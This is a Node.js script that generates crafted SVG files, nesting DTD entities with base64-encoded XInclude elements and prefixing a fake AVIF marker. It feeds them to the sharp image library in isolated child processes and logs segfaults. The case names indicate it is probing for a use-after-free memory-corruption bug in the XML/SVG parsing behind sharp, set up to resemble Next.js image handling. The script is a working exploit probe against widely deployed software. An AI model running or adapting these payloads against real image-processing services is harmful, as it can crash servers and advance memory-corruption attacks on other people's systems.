const sharp = require('sharp');
const NS = 'http://www.w3.org/2001/XInclude';
const MARK = '<!--ftypavif-->';
const ROOT = '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xi="' + NS + '" width="1" height="1">';
const b64 = (t) => 'data:image/svg+xml;base64,' + Buffer.from(t).toString('base64');
const include = (href) => `<xi:include xmlns:xi="${NS}" href="${href}" parse="xml"/>`;
const innerDoc = (name, val = 'R') => `<!DOCTYPE svg [<!ENTITY ${name} "${val}">]><svg xmlns="http://www.w3.org/2000/svg"/>`;
function doc(k, val = 'R') {
  let s = MARK + '<!DOCTYPE svg [\n';
  for (let i = 0; i < k; i++) s += `  <!ENTITY e${i} '${include(b64(innerDoc('e' + i, val)))}'>\n`;
  s += ']>\n' + ROOT + Array.from({length: k}, (_, i) => `&e${i};`).join('') + '\n</svg>\n';
  return Buffer.from(s);
}
const cases = [];
for (const k of [5, 8, 12, 16, 20, 24, 32]) {
  cases.push([`uaf_${k}`, doc(k, 'R')]);
  cases.push([`uafL_${k}`, doc(k, 'A'.repeat(199) + 'Z')]);
}
(async () => {
  const out = [];
  for (const [name, buf] of cases) {
    // spawn child to isolate segfaults; run 3 reps with fresh or reused sharp like Next
    const { execFileSync } = require('child_process');
    const fs = require('fs');
    fs.writeFileSync('/tmp/probe.svg', buf);
    const res = [];
    for (let r = 0; r < 3; r++) {
      try {
        const o = execFileSync(process.execPath, ['-e', "require('sharp')(require('fs').readFileSync('/tmp/probe.svg'),{limitInputPixels:268402689}).timeout({seconds:7}).resize(64,undefined,{withoutEnlargement:true}).jpeg({quality:55}).toBuffer().then(b=>console.log('OK:'+b.length),e=>console.log('ERR:'+String(e.message).slice(0,80)))"], {timeout: 10000}).toString().trim();
        res.push(o);
      } catch (e) {
        res.push('SIG:' + (e.signal || e.status));
      }
    }
    out.push(name + '=' + res.join(','));
  }
  console.log('FP_RESULT ' + JSON.stringify(out));
})();
